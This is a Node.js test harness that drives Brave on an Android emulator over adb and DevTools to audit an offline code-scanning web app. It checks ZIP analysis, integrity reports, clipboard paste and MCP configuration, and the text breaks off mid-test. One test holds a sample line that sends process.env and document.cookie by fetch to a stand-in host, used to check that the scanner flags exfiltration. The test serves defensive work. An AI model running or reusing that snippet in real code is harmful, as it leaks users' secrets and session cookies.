import {execFileSync} from "node:child_process";
import fs from "node:fs";
const URL = process.env.ANDROID_AUDIT_URL || "https://jakcmencz.github.io/sentinel-ir-pwa/";
const BUILD = process.env.ANDROID_AUDIT_BUILD || "706bdcc7";
const UPDATE_BUILD = process.env.ANDROID_UPDATE_BUILD;
let updateEvidence;
const ownOrigin = new globalThis.URL(URL).origin;
const PKG = "com.brave.browser";
const sleep = ms => new Promise(r=>setTimeout(r,ms));
const adb = (...args) => execFileSync("adb",args,{timeout:30000,maxBuffer:8*1024*1024}).toString().trim();
const screen = name => { try {fs.writeFileSync("evidence/"+name+".png",execFileSync("adb",["exec-out","screencap","-p"],{timeout:10000,maxBuffer:8*1024*1024}));} catch(e){console.log("Screenshot failed",e.message)} };
const dump = () => {try{adb("shell","uiautomator","dump","/sdcard/window.xml");return adb("shell","cat","/sdcard/window.xml");}catch{return "";}};
const nodes = xml=>[...xml.matchAll(/<node\b[^>]+>/g)].map(m=>{let a=Object.fromEntries([...m[0].matchAll(/([\w-]+)="([^"]*)"/g)].map(x=>[x[1],x[2]])); return {label:a.text||a["content-desc"],bounds:a.bounds,id:a["resource-id"],cls:a.class};});
function nativeTap(node){const v=node.bounds.match(/\d+/g).map(Number);adb("shell","input","tap",String(Math.round((v[0]+v[2])/2)),String(Math.round((v[1]+v[3])/2)));}
function launch(){adb("shell","am","start","-a","android.intent.action.VIEW","-d",URL,"-p",PKG);}
let ws, rid=0, pending=new Map(), failures=[];
async function cdp(method,params={}){return new Promise((resolve,reject)=>{let id=++rid;let t=setTimeout(()=>{pending.delete(id);reject(Error("CDP timeout "+method));},15000);pending.set(id,{resolve:x=>{clearTimeout(t);resolve(x)},reject:e=>{clearTimeout(t);reject(e)}});ws.send(JSON.stringify({id,method,params}));});}
async function evalJS(expression){const r=await cdp("Runtime.evaluate",{expression,returnByValue:true,awaitPromise:true});if(r.exceptionDetails)throw Error(r.exceptionDetails.text);return r.result.value;}
async function connect(){
  const raw=adb("shell","cat","/proc/net/unix");
  let sockets=[...raw.matchAll(/@([^\s]*devtools_remote[^\s]*)/g)].map(m=>m[1]).filter(x=>!x.includes("webview"));
  for (const sock of [...new Set(sockets)]) {
    try {
      adb("forward","tcp:9222","localabstract:"+sock);
      const list=await (await fetch("http://127.0.0.1:9222/json/list",{signal:AbortSignal.timeout(2000)})).json();
      const p=list.find(x=>x.type==="page"&&x.url.startsWith(URL));
      if(!p) continue;
      ws?.close(); ws=new WebSocket(p.webSocketDebuggerUrl);
      await new Promise((resolve,reject)=>{let t=setTimeout(()=>reject(Error("WS timeout")),4000);ws.addEventListener("open",()=>{clearTimeout(t);resolve()},{once:true});ws.addEventListener("error",()=>{clearTimeout(t);reject(Error("WS error"))},{once:true});});
      ws.addEventListener("message",e=>{let m=JSON.parse(e.data);if(m.id&&pending.has(m.id)){let p=pending.get(m.id);pending.delete(m.id);m.error?p.reject(Error(JSON.stringify(m.error))):p.resolve(m.result);}
      if(m.method==="Page.javascriptDialogOpening"){dialogs.push(m.params.message);cdp("Page.handleJavaScriptDialog",{accept:/Discard the current ZIP analysis/.test(m.params.message)}).catch(e=>console.log("dialog",e.message));}
      if(offline&&m.method==="Network.requestWillBeSent"&&/^https?:/.test(m.params.request.url))requests.push(m.params.request.url);
      if(offline&&m.method==="Runtime.exceptionThrown")errors.push(m.params.exceptionDetails.text);
    });
    await cdp("Page.enable"); await cdp("Network.enable");await cdp("Runtime.enable");
      return true;
    } catch(e) {console.log("connect",sock,e.message);}
  }
  return false;
}
async function waitFor(fn,ms=20000){let end=Date.now()+ms;let last;while(Date.now()<end){try{last=await fn();if(last)return last;}catch(e){last=e.message;}await sleep(600);}throw Error("Timed out. Last: "+String(last));}
function must(x,msg){if(!x)throw Error(msg);}
async function step(name,fn){try{await fn(); console.log("PASS:",name);screen(name.replace(/\W+/g,"-"));}catch(e){console.log("FAIL:",name,e.message);failures.push(name+": "+e.message);screen("FAIL-"+name.replace(/\W+/g,"-"));}}
async function tap(sel,label){
  await evalJS(`document.querySelector(${JSON.stringify(sel)}).scrollIntoView({block:"center",inline:"center"}); true`);
  await sleep(900);
  let xml=nodes(dump());
  let n=xml.find(n=>n.label===label&&n.bounds&&n.bounds!=="[0,0][0,0]");
  if(n){nativeTap(n);console.log("Native ADB tap:",label);}
  else {
    let a=await evalJS(`(()=>{let r=document.querySelector(${JSON.stringify(sel)}).getBoundingClientRect();const v=window.visualViewport;return {x:r.x+r.width/2-(v?.offsetLeft||0),y:r.y+r.height/2-(v?.offsetTop||0)};})()`);
    await cdp("Input.dispatchTouchEvent",{type:"touchStart",touchPoints:[a]}); await cdp("Input.dispatchTouchEvent",{type:"touchEnd",touchPoints:[]});
    console.log("Android CDP touch:",label);
  }
  await sleep(900);
}
async function openReady(){
  launch();
  let launcherRecoveries=0;
  for(let i=0;i<30;i++){
    await sleep(1500);
    if(await connect()){await sleep(900);const promo=nodes(dump()).find(n=>n.id==="com.brave.browser:id/tvNotNow"&&n.label==="Not now");if(promo){nativeTap(promo);await sleep(1300);continue}return}
    let ui=nodes(dump());
    console.log("Brave UI:",ui.filter(x=>x.label).map(x=>x.label).join(" | ").slice(0,2000));
    // Only the disposable emulator home launcher (not Brave or PWA) may
    // have an ANR overlay after boot. Dismiss its observed Close app control.
    // Retry at most twice; this is infrastructure recovery, not an app PASS.
    if(ui.some(x=>/^Pixel Launcher (?:isn't responding|is not responding)$/i.test(x.label||""))){
      const close=ui.find(x=>x.label==="Close app"&&x.bounds);
      if(!close||launcherRecoveries>=2)throw Error("Pixel Launcher ANR persisted after bounded recovery");
      screen("launcher-anr-"+launcherRecoveries);
      nativeTap(close);launcherRecoveries++;console.log("Closed unresponsive emulator Pixel Launcher",launcherRecoveries);
      await sleep(2500);launch();continue;
    }
    // First-run UI of the disposable emulator; decline optional sharing.
    if(ui.some(x=>x.label==="Set Brave as your default browser app?")) {
      let brave=ui.find(x=>x.label==="Brave"); if(brave){console.log("Select Brave:",brave.bounds);nativeTap(brave);}
      await sleep(500);
      let set=nodes(dump()).find(x=>x.label==="Set as default"); if(set){console.log("Confirm default:",set.bounds);nativeTap(set);}
      await sleep(1500);continue;
    }
    let n=ui.find(x=>/^(Not now|No thanks|Skip|Maybe later|Continue|Get started|Start browsing|Done|Accept and continue|No, thanks|Dismiss|Cancel)$/i.test(x.label||""));
    if(n){console.log("Onboarding tap:",n.label,n.bounds);nativeTap(n);await sleep(1200);continue;}
    if(i%4===3)launch();
  }
  throw Error("Could not reach Brave page via Android DevTools. See screenshots.");
}
function assertions(c,s,initial,agent){
  const e=c.expected, issues=[];
  const eq=(name,v,w)=>{if(!isDeepStrictEqual(v,w))issues.push({assertion:name,expected:w,actual:v??null})};
  const ok=(name,v)=>{if(!v)issues.push({assertion:name,expected:true,actual:!!v})};
  const report=s.report, files=report?.files||[];
  if(e.state)eq("state",s.state,e.state);
  if(e.scan)eq("scan",s.scan,e.scan);
  if(e.noReport)eq("No report",report,null);
  if(e.acceptableStates)ok("acceptable state",e.acceptableStates.includes(s.state));
  if(e.ifDoneComplete!==undefined&&s.state==="done")eq("complete count",report?.coverage?.complete,e.ifDoneComplete);
  if(e.noComplete)ok("No successful analysis for malformed archive",files.every(f=>f.analysisStatus!=="Complete"));
  if(e.noCompleteExcept)ok("Only legitimate neighboring entry can complete",files.every(f=>f.path===e.noCompleteExcept||f.analysisStatus!=="Complete"));
  if(e.coverage)for(const[k,v]of Object.entries(e.coverage))eq("coverage."+k,report?.coverage?.[k],v);
  if(e.initialCoverage)for(const[k,v]of Object.entries(e.initialCoverage))eq("first batch coverage."+k,initial?.report?.coverage?.[k],v);
  if(e.files)for(const f of e.files){
    const row=files.filter(x=>x.path===f.path)[f.occurrence||0];ok("entry present "+f.path,!!row);if(!row)continue;
    for(const[k,v]of Object.entries(f)){
      if(k==="path"||k==="occurrence")continue;
      if(k==="pathWarningsContains")for(const w of v)ok(f.path+" warning "+w,row.pathWarnings?.includes(w));
      else eq(f.path+" "+k,row[k],v);
    }
  }
  if(report){
    eq("unique entry ids",new Set(files.map(x=>x.entry)).size,files.length);
    eq("coverage total",report.coverage.totalFiles,files.length);
    eq("coverage denominator",report.coverage.analyzed+report.coverage.failed+report.coverage.skippedByBudget+report.coverage.candidatesNotProcessed+report.coverage.notEligible,files.length);
    eq("coverage percent",report.coverage.percent,files.length?Math.floor(report.coverage.analyzed*100/files.length):0);
    ok("no risk assigned to incomplete/non-parsed",files.every(f=>f.analysisStatus==="Complete"||!f.risk));
  }
  if(e.canaries){
    ok("agent export present",!!agent);
    if(agent){eq("agent schema",agent.schema,"sentinel-ir-zip-agent-summary-v1");for(const marker of e.canaries)ok("agent excludes canary "+marker,!JSON.stringify(agent).includes(marker));}
    if(report)ok("detailed report excludes source",!JSON.stringify(report).includes(e.canaries[0]));
  }
  return issues;
}
import {join,resolve} from "node:path";
import {isDeepStrictEqual} from "node:util";
import {createHash} from "node:crypto";
const fixtureDir=resolve(process.argv[2]||"fixtures"), shard=Number(process.argv[3]||0), shardCount=Number(process.argv[4]||1);
const {cases}=JSON.parse(fs.readFileSync(join(fixtureDir,"manifest.json"),"utf8"));
const mine=cases.filter((_,i)=>i%shardCount===shard);
const results=[],requests=[],errors=[],dialogs=[];
let offline=false, build="", version="";
const pageInfo=()=>evalJS("({build:document.querySelector('#app-build')?.textContent,online:navigator.onLine,brave:!!navigator.brave,cache:document.querySelector('#offline-status')?.dataset.cache,ua:navigator.userAgent})");
const click=id=>evalJS("(()=>{const e=document.getElementById("+JSON.stringify(id)+");if(!e||e.disabled||e.hidden)return false;e.click();return true})()");
const visible=id=>evalJS("(()=>{const e=document.getElementById("+JSON.stringify(id)+");return !!e&&!e.hidden&&!e.disabled&&e.getClientRects().length>0})()");
const terminal=()=>waitFor(()=>evalJS("(()=>{const d=document.querySelector('#archive-panel').dataset;return d.state==='error'||d.state==='done'&&d.scan!=='running'})()"),150000);
async function installDownloadObserver(){
  // Instrument app-generated Blob exports in the audit browser only. This
  // is not a native Downloads UI test; those are run separately.
  await evalJS("(()=>{if(window.__zipAuditHook)return true;window.__zipAuditHook=true;window.__zipAuditReports=[];const create=URL.createObjectURL.bind(URL);URL.createObjectURL=function(b){const u=create(b);if(b.type==='application/json')b.text().then(text=>window.__zipAuditReports.push({u,text}));return u};const click=HTMLAnchorElement.prototype.click;HTMLAnchorElement.prototype.click=function(){if(this.download&&this.href.startsWith('blob:')&&/^sentinel-ir-zip-/.test(this.download))return;return click.call(this)};return true})()");
}
async function report(id){
  if(!(await visible(id)))return null;
  await evalJS("window.__zipAuditReports=[];true");
  must(await click(id),"Export button unavailable "+id);
  await waitFor(()=>evalJS("window.__zipAuditReports.length>0"),8000);
  const raw=await evalJS("window.__zipAuditReports[0].text");
  return JSON.parse(raw);
}
async function snapshot(){
 const s=await evalJS("(()=>{let p=document.querySelector('#archive-panel');return {state:p.dataset.state,scan:p.dataset.scan,status:document.querySelector('#archive-status').textContent,summary:document.querySelector('#archive-summary').innerText}})()");
 s.report=await report("archive-download-report");return s;
}
async function injectFile(c, inputId="archive-input"){
 const bytes=fs.readFileSync(join(fixtureDir,c.file));
 must(bytes.length===c.bytes&&createHash("sha256").update(bytes).digest("hex")===c.sha256,"Fixture integrity mismatch "+c.id);
 must(bytes.length<=17*1024*1024,"Unexpectedly large synthetic fixture");
 await evalJS("window.__zipAuditChunks=[];true");
 for(let i=0;i<bytes.length;i+=65536){
   const b64=bytes.subarray(i,i+65536).toString("base64");
   await evalJS("window.__zipAuditChunks.push(Uint8Array.from(atob("+JSON.stringify(b64)+"),c=>c.charCodeAt(0)));true");
 }
 await evalJS("(()=>{const t=new DataTransfer();t.items.add(new File(window.__zipAuditChunks,"+JSON.stringify(c.file.split("/").pop())+",{type:'application/zip'}));window.__zipAuditChunks=[];const e=document.getElementById("+JSON.stringify(inputId)+");e.files=t.files;e.dispatchEvent(new Event('change',{bubbles:true}));return true})()");
 if(inputId==="archive-input")await waitFor(()=>evalJS("document.querySelector('#archive-panel').dataset.state!=='idle'"),12000);
}
function save(){
 fs.mkdirSync("evidence",{recursive:true});
 fs.writeFileSync("evidence/zip-results.json",JSON.stringify({platform:"Android API 33 actual Brave (emulator)",build,version,offline,shard,shardCount,fixtureCount:mine.length,fixtureInjection:"synthetic File through actual app ZIP input via Android browser CDP",exports:"actual app-generated Blob JSON, native download separately tested",results,requests,errors,dialogs},null,2));
}
async function prepareOffline(){
 console.log("Android SDK",adb("shell","getprop","ro.build.version.sdk"),"ABI",adb("shell","getprop","ro.product.cpu.abilist"));
 version=adb("shell","dumpsys","package",PKG).match(/versionName=[^\n]+/)?.[0]||"unknown";
 await openReady();
 await waitFor(()=>evalJS("document.querySelector('#offline-status')?.dataset.cache==='ready'"),90000);
 let info=await pageInfo();must(info.build===BUILD&&info.online&&info.brave,"Wrong online build or no Brave");build=info.build;
 console.log("ONLINE",JSON.stringify(info));
 if(UPDATE_BUILD){
   await tap("#mcp-review-pause","Pause browser AI for MCP");
   await waitFor(()=>evalJS("document.getElementById('mcp-pause-status').dataset.state==='paused'"),12000);
   fs.cpSync(process.env.ANDROID_UPDATE_DIST,process.env.ANDROID_ORIGIN_DIR,{recursive:true,force:true});
   await evalJS("navigator.serviceWorker.getRegistration().then(r=>r.update()).then(()=>true)");
   await waitFor(()=>evalJS("navigator.serviceWorker.getRegistration().then(r=>Boolean(r.waiting)&&!document.getElementById('update-button').hidden)"),90000);
 }
 if(process.env.AUDIT_SERVER_PID){
   // Positive warm-cache load succeeded. Stop the local patched-build
   // server and remove Android's reverse TCP mapping before offline restart.
   process.kill(Number(process.env.AUDIT_SERVER_PID),"SIGTERM");
   await waitFor(async()=>{try{await fetch(URL,{signal:AbortSignal.timeout(1000)});return false}catch{return true;}},10000);
   adb("reverse","--remove","tcp:"+new globalThis.URL(URL).port);
   console.log("Patched origin server stopped and reverse mapping removed");
 }
 adb("shell","cmd","connectivity","airplane-mode","enable");
 adb("shell","svc","wifi","disable");adb("shell","svc","data","disable");
 await waitFor(()=>evalJS("!navigator.onLine"),30000);
 let radio={airplane:adb("shell","settings","get","global","airplane_mode_on"),wifi:adb("shell","settings","get","global","wifi_on"),mobileDataPreference:adb("shell","settings","get","global","mobile_data")};
 must(radio.airplane==="1"&&radio.wifi==="0","Android OS radio state not offline");offline=true;
 if(UPDATE_BUILD){
   await tap("#update-button","Update ready");
   await waitFor(()=>evalJS("document.getElementById('update-button').textContent==='Finish AI review first'"),15000);
   const stillPaused=await evalJS("navigator.locks.query().then(s=>document.getElementById('mcp-pause-status').dataset.state==='paused'&&s.held.some(x=>x.name==='sentinel-ir-pwa:browser-review'))");
   must(stillPaused&&(await pageInfo()).build===BUILD,"Offline update silently released the MCP pause");screen("update-blocked-MCP-pause");
   await tap("#mcp-review-resume","Resume browser AI");
   await tap("#update-button","Finish AI review first");
   await waitFor(()=>evalJS("document.getElementById('app-build')?.textContent==="+JSON.stringify(UPDATE_BUILD)+"&&document.getElementById('offline-status')?.dataset.cache==='ready'"),90000);
   const updated=await pageInfo();must(!updated.online&&updated.build===UPDATE_BUILD,"Cached update did not activate offline");
   updateEvidence={oldBuild:BUILD,newBuild:UPDATE_BUILD,stillPaused,updatedOffline:true};console.log("ANDROID UPDATE PASS",JSON.stringify(updateEvidence));screen("update-applied-offline");
 }
 ws.close();adb("shell","am","force-stop",PKG);await sleep(1000);await openReady();
 await waitFor(()=>evalJS("document.querySelector('#offline-status')?.dataset.cache==='ready'"),90000);
 info=await pageInfo();must(info.build===(UPDATE_BUILD||BUILD)&&!info.online&&info.brave,"Cold start not actually offline");build=info.build;offline=true;
 console.log("OFFLINE",JSON.stringify({radio,info}));screen("offline-start");
 await installDownloadObserver();
}
const fixture=id=>cases.find(c=>c.id===id);
const getText=id=>evalJS("document.getElementById("+JSON.stringify(id)+").textContent");
async function clearArchive(){
  for(let i=0;i<3&&await visible("archive-clear");i++){await click("archive-clear");await sleep(100);}
  await waitFor(()=>evalJS("['idle','error'].includes(document.querySelector('#archive-panel').dataset.state)"));
}
async function autoCheck(yes){await evalJS("(()=>{const e=document.getElementById('archive-auto');e.checked="+yes+";e.dispatchEvent(new Event('change',{bubbles:true}));return true})()");}
async function openZip(id,auto=true){
  await clearArchive();await autoCheck(auto);await injectFile(fixture(id));await terminal();
  must(await evalJS("document.querySelector('#archive-panel').dataset.state==='done'"),"ZIP inventory failed "+id);
}
async function waitIntegrity(){
  await waitFor(()=>evalJS("!document.getElementById('archive-integrity-summary').hidden"),100000);
}
async function verify(id,counts,auto=false){
  await openZip(id,auto);
  const old=await report("archive-download-agent");
  must(await click("archive-integrity-run"),"Verify disabled");await waitIntegrity();
  const safe=await report("archive-download-agent"),full=await report("archive-download-report");
  must(safe&&full,"Integrity report missing");
  must(safe.analysisId===full.analysisId&&safe.revision===full.revision,"Report identity differs");
  if(old){must(old.analysisId===safe.analysisId&&safe.revision>old.revision,"Checksum revision stale");}
  must(full.integrity.archiveSha256===fixture(id).sha256,"Whole ZIP hash wrong");
  must(!safe.integrity.publisherVerified,"False publisher trust");
  for(const [k,v] of Object.entries(counts))must(full.integrity.counts[k]===v&&safe.integrity.counts[k]===v,k+" expected "+v+" actual "+JSON.stringify(full.integrity.counts));
  must(!/[0-9a-f]{64}|SYNTHETIC_CANARY|private-SYNTHETIC_CANARY/.test(JSON.stringify(safe)),"Agent export privacy leak");
  return {counts:full.integrity.counts,analysisId:safe.analysisId,revision:safe.revision};
}
async function chooseComparison(a,b){
  await evalJS("document.getElementById('compare-panel').open=true;true");
  await injectFile(fixture(a),"compare-before");await injectFile(fixture(b),"compare-after");
}
async function compare(a,b,expect){
  await chooseComparison(a,b);
  must(await click("compare-start"),"compare disabled");
  await waitFor(()=>evalJS("document.getElementById('compare-panel').dataset.comparison==='complete'"),120000);
  const summary=await getText("compare-summary");
  for(const wanted of expect)must(summary.includes(wanted),"Missing "+wanted+" in "+summary);
  return summary;
}
const metrics=[];
async function memory(label){
  let heap=null,pssKiB=null,raw="";
  try{const h=await cdp("Runtime.getHeapUsage");heap={used:h.usedSize,total:h.totalSize};}catch{}
  try{
    raw=adb("shell","dumpsys","meminfo",PKG);
    const values=[...raw.matchAll(/TOTAL PSS:\s*([\d,]+)/g)].map(m=>Number(m[1].replace(/,/g,"")));
    if(values.length)pssKiB=values.reduce((a,b)=>a+b,0);
    fs.writeFileSync("evidence/mem-"+label.replace(/\W+/g,"-")+".txt",raw);
  }catch(e){console.log("Memory sample unavailable:",e.message);}
  const row={label,heap,bravePackagePssKiB:pssKiB};metrics.push(row);console.log("MEM",JSON.stringify(row));return row;
}
async function freshEditor(){
  await evalJS("(()=>{const e=document.getElementById('source');e.value='const STRESS_DRAFT_CANARY = 123;';e.dispatchEvent(new Event('input',{bubbles:true}));return true})()");
  return await evalJS("document.getElementById('source').value");
}


const tests=[];
function test(name,fn){tests.push([name,fn])}
const sourceValue=()=>evalJS("document.getElementById('source').value");
async function fillSource(expr){await evalJS("(()=>{const e=document.getElementById('source');e.value="+expr+";e.dispatchEvent(new Event('input',{bubbles:true}));return true})()")}
async function installPasteObserver(){await evalJS(`(()=>{window.__pastes=[];document.addEventListener('paste',e=>{const r={trusted:e.isTrusted,target:e.target.id,chars:e.clipboardData?.getData('text/plain').length??null};queueMicrotask(()=>{r.prevented=e.defaultPrevented;window.__pastes.push(r)})});return true})()`)}
const lastPaste=()=>evalJS("window.__pastes.at(-1)");
async function seedClipboard(expr){
 // The audit button exists only in the disposable browser DOM. Trusted touch
 // runs the real Clipboard API; subsequent Android Paste action must deliver
 // an isTrusted clipboard event. No fake clipboard or synthetic paste.
 await evalJS("(()=>{document.getElementById('source').blur();document.getElementById('audit-clipboard-seed')?.remove();const b=document.createElement('button');b.id='audit-clipboard-seed';b.textContent='Audit seed clipboard';b.style.cssText='position:fixed;top:80px;left:8px;z-index:2147483647;padding:15px;background:white;color:black';window.__seed='pending';b.onclick=async()=>{try{await navigator.clipboard.writeText("+expr+");window.__seed='ok'}catch(e){window.__seed='error:'+String(e)}finally{b.remove()}};document.body.append(b);return true})()");
 await sleep(600);await tap('#audit-clipboard-seed','Audit seed clipboard');let state=await waitFor(()=>evalJS("window.__seed==='pending'?null:window.__seed"),15000);must(state==="ok","OS clipboard seed failed: "+state);await sleep(4500);
}
async function focusSource(select='end'){
 await tap("#source","Source code");await sleep(400);
 await evalJS("(()=>{const e=document.getElementById('source');e.focus();"+(select==='all'?"e.select();":"e.setSelectionRange(e.value.length,e.value.length);")+"return true})()");
 await sleep(600);
}
async function nativeKeyPaste(target='source'){
 let count=await evalJS("window.__pastes.length");adb("shell","input","keyevent","279");await sleep(900);
 if(await evalJS("window.__pastes.length")===count){console.log("KEYCODE_PASTE not delivered; trying actual Android Ctrl+V key combination");adb("shell","input","keycombination","113","50");}
 await waitFor(()=>evalJS("window.__pastes.length>"+count),10000);const e=await lastPaste();must(e.trusted&&e.target===target,"not trusted native paste "+JSON.stringify(e));return e;
}
async function nativeLongPressPaste(){
 const count=await evalJS("window.__pastes.length");
 await evalJS("document.getElementById('source').scrollIntoView({block:'center'});true");await sleep(700);
 const pt=await evalJS("(()=>{const r=document.getElementById('source').getBoundingClientRect(),v=window.visualViewport;return{x:r.x+Math.min(50,r.width/2)-(v?.offsetLeft||0),y:r.y+Math.min(35,r.height/2)-(v?.offsetTop||0)}})()");
 await cdp("Input.dispatchTouchEvent",{type:"touchStart",touchPoints:[pt]});await sleep(50);await cdp("Input.dispatchTouchEvent",{type:"touchEnd",touchPoints:[]});await sleep(700);const adjusted=await evalJS("(()=>{const r=document.getElementById('source').getBoundingClientRect(),v=window.visualViewport;return{x:r.x+Math.min(50,r.width/2)-(v?.offsetLeft||0),y:r.y+Math.min(35,r.height/2)-(v?.offsetTop||0)}})()");await cdp("Input.dispatchTouchEvent",{type:"touchStart",touchPoints:[adjusted]});await sleep(950);await cdp("Input.dispatchTouchEvent",{type:"touchEnd",touchPoints:[]});await sleep(900);screen("longpress-menu");
 const item=nodes(dump()).find(n=>/^Paste$/i.test(n.label||"")&&n.bounds&&n.bounds!=="[0,0][0,0]");
 if(!item){console.log("Native context menu",nodes(dump()).filter(n=>n.label));throw Error("Native long-press Paste control not observed")}
 nativeTap(item);await waitFor(()=>evalJS("window.__pastes.length>"+count),10000);const ev=await lastPaste();must(ev.trusted&&ev.target==="source","not native trusted paste");return ev
}
async function captureClipboard(){
 // Paste OS clipboard into a temporary inert textarea, never execute text.
 await evalJS("(()=>{document.getElementById('audit-clipboard-receiver')?.remove();const t=document.createElement('textarea');t.id='audit-clipboard-receiver';t.style.cssText='position:fixed;left:8px;top:100px;width:90vw;height:100px;z-index:2147483647';document.body.append(t);t.focus();return true})()");await sleep(500);
 const ev=await nativeKeyPaste("audit-clipboard-receiver");const text=await evalJS("document.getElementById('audit-clipboard-receiver').value");await evalJS("document.getElementById('audit-clipboard-receiver').remove();true");return {ev,text}
}

test("actual Android offline browser AI availability + path-free native prompt",async()=>{
  await fillSource(JSON.stringify('const secret=JSON.stringify(process.env); fetch("https://example.invalid",{body:secret}); const PRIVATE_SYNTHETIC_ANDROID_AUDIT=document.cookie; fetch("/synthetic",{body:PRIVATE_SYNTHETIC_ANDROID_AUDIT});'));
  await click("analyze-button");await waitFor(()=>evalJS("document.querySelector('#result-panel').dataset.state==='done'"),60000);
  await evalJS("document.getElementById('local-ai').open=true;true");
  await tap("#local-ai-check","Check model");await waitFor(()=>evalJS("document.querySelector('#local-ai-status').dataset.state!=='checking'"),15000);
  const state=await evalJS("document.querySelector('#local-ai-status').dataset.state");
  must(["available","unavailable","downloadable","downloading"].includes(state),"Unexpected model state "+state);
  const text=await getText("local-ai-preview");must(text.includes('totalSignals')&&!text.includes('PRIVATE_SYNTHETIC_ANDROID_AUDIT')&&!text.includes('example.invalid'),"Unsafe prompt preview");
  must(text.includes('Sentinel checkpoint exactly: \"Analysis complete. Reported risk: CRITICAL.\"'),'Literal risk checkpoint missing');
  const summary=JSON.parse(text.split("\n\n")[1]);must(summary.risk==='critical'&&summary.unknownSignalCount===0,"Critical metadata incorrect");for(const id of ['env_dump','env_exfiltration','browser_storage_dump','browser_exfiltration'])must(summary.signals.some(s=>s.rule===id),"Missing fixed engine rule "+id);
  await tap("#local-ai-copy","Copy offline AI prompt");await waitFor(()=>evalJS("document.querySelector('#local-ai-message').textContent.includes('Prompt copied')"),15000);
  const cap=await captureClipboard();must(cap.ev.trusted&&cap.text===text,"Native clipboard prompt differs");
  if(state!=="available")must(await evalJS("document.getElementById('local-ai-explain').disabled"),"Unavailable model button enabled");
  return {state,realLanguageModelType:await evalJS("typeof globalThis.LanguageModel"),nativeTrusted:cap.ev.trusted,bytes:cap.text.length};
});
test("ZIP superscript Windows names analyzed but not trusted for checksum",async()=>{
  await openZip("device-names");const r=await report("archive-download-report");
  const x=r.files.find(f=>f.path==="COM¹.js"),normal=r.files.find(f=>f.path==="ordinary².js");
  must(x?.analysisStatus==="Complete"&&x.pathWarnings?.includes("path_windows_compatibility"),"Device warning missing");
  must(normal?.analysisStatus==="Complete"&&!normal.pathWarnings?.length,"Normal Unicode incorrectly blocked");
  must(await click("archive-integrity-run"),"Verify disabled");await waitIntegrity();
  const full=await report("archive-download-report"),agent=await report("archive-download-agent");
  must(full.integrity.counts.matched===0&&full.integrity.counts.invalidManifests===1,"Untrusted manifest claimed match");
  must(!JSON.stringify(agent).includes("COM¹")&&!JSON.stringify(agent).includes("ordinary²")&&!JSON.stringify(agent).includes("PRIVATE_SYNTHETIC"),"Agent export leak");
  return {complete:r.coverage.complete,invalid:full.integrity.counts.invalidManifests};
});
test("valid Unicode archive and exact SHA-256 offline",async()=>verify("valid-unicode",{matched:1,mismatched:0,invalidManifests:0},true));
test("offline comparison detects changed, added, removed",async()=>compare("compare-before","compare-after",["1 changed","1 added","1 removed","1 same bytes"]));
test("local MCP formatter refuses reserved Windows names and accepts ordinary Unicode",async()=>{
 await evalJS("document.getElementById('mcp-offline').open=true;true");
 const wpath=(...parts)=>parts.join(String.fromCharCode(92));
 const toolsPath=wpath("C:","Tools","sentinel-ir-local"),badPath=wpath("C:","Work","COM¹"),goodPath=wpath("C:","Work","ordinary²");
 const set=(id,value)=>evalJS("(()=>{const e=document.getElementById("+JSON.stringify(id)+");e.value="+JSON.stringify(value)+";e.dispatchEvent(new Event('input',{bubbles:true}));e.dispatchEvent(new Event('change',{bubbles:true}));return true})()");
 const state=()=>evalJS("(()=>{const ids=['client','node','tools','project','excludes'];return Object.fromEntries(ids.map(x=>[x,document.getElementById('mcp-offline-'+x).value]).concat([['status',document.getElementById('mcp-offline-config-status').textContent],['disabled',document.getElementById('copy-mcp-offline-config').disabled]]))})()");
 console.log("MCP initial",JSON.stringify(await state()));
 await set("mcp-offline-client","stdio");await set("mcp-offline-node","node");await set("mcp-offline-excludes","");await set("mcp-offline-tools",toolsPath);await set("mcp-offline-project",badPath);
 const reserved=await state();console.log("MCP reserved",JSON.stringify(reserved));
 must(reserved.tools===toolsPath&&reserved.project===badPath,"Harness did not write exact path");
 must(await evalJS("document.getElementById('copy-mcp-offline-config').disabled"),"Reserved MCP path accepted");
 await set("mcp-offline-project",goodPath);
 await sleep(400);
 const normal=await state();console.log("MCP normal",JSON.stringify(normal));
 await evalJS("document.getElementById('mcp-offline-config-status').scrollIntoView({block:'center'});true");
 must(normal.tools===toolsPath&&normal.project===goodPath,"Harness changed valid path");
 must(!normal.disabled,"Normal Unicode path rejected: "+JSON.stringify(normal));
 const cfg=JSON.parse(await getText("mcp-offline-config"));must(cfg.args.at(-1)===goodPath,"Wrong MCP root");
 await tap("#copy-mcp-offline-config","Copy configuration");await waitFor(()=>evalJS("document.getElementById('copy-mcp-offline-config').textContent==='Copied'"),15000);
 const cap=await captureClipboard();must(cap.ev.trusted&&JSON.parse(cap.text).args.at(-1)===goodPath,"Native OS clipboard path differs");
 await set("mcp-offline-project","C:/Work/ordinary²");
 const slash=await state();must(!slash.disabled,"Slash-form local Windows path rejected: "+JSON.stringify(slash));
 await set("mcp-offline-tools","/home/demo/tools");await set("mcp-offline-project","/home/demo/project");
 const posix=await state();must(!posix.disabled,"POSIX path rejected: "+JSON.stringify(posix));
 return {reservedRejected:true,unicodeAccepted:true,nativeTrusted:cap.ev.trusted,normal,slash,posix}
});
test("native fullscreen keyboard and landscape round-trip preserve editor",async()=>{
 await evalJS("document.getElementById('source').blur();true");await fillSource(JSON.stringify("const OFFLINE_ANDROID_DRAFT = 1;\n"));
 await tap("#editor-fullscreen-button","Full screen");await waitFor(()=>evalJS("document.getElementById('editor-wrap').classList.contains('is-fullscreen')"));
 await tap("#source-fullscreen-keyboard","Show keyboard");await waitFor(()=>evalJS("document.activeElement?.id==='source'&&!document.getElementById('source').readOnly"));
 const keyboard=adb("shell","dumpsys","input_method").split("\n").filter(x=>/mInputShown=|isInputViewShown=|mShowRequested=/.test(x)).slice(0,8);
 // Android input text is delivered as native key events to the focused editor.
 await evalJS("(()=>{let e=document.getElementById('source');e.setSelectionRange(e.value.length,e.value.length);return true})()");
 adb("shell","input","text","NATIVE_ANDROID_42");await waitFor(()=>evalJS("document.getElementById('source').value.includes('NATIVE_ANDROID_42')"));
 await evalJS("document.getElementById('source').blur();true");adb("shell","input","keyevent","KEYCODE_BACK");await sleep(600);
 adb("shell","settings","put","system","accelerometer_rotation","0");adb("shell","settings","put","system","user_rotation","1");
 let landscape=false;try{await waitFor(()=>evalJS("matchMedia('(orientation: landscape)').matches"),12000);landscape=true}catch{console.log("Landscape rotation not observed; checking portrait recovery");}
 screen("fullscreen-landscape");adb("shell","settings","put","system","user_rotation","0");
 await waitFor(()=>evalJS("matchMedia('(orientation: portrait)').matches"),12000);
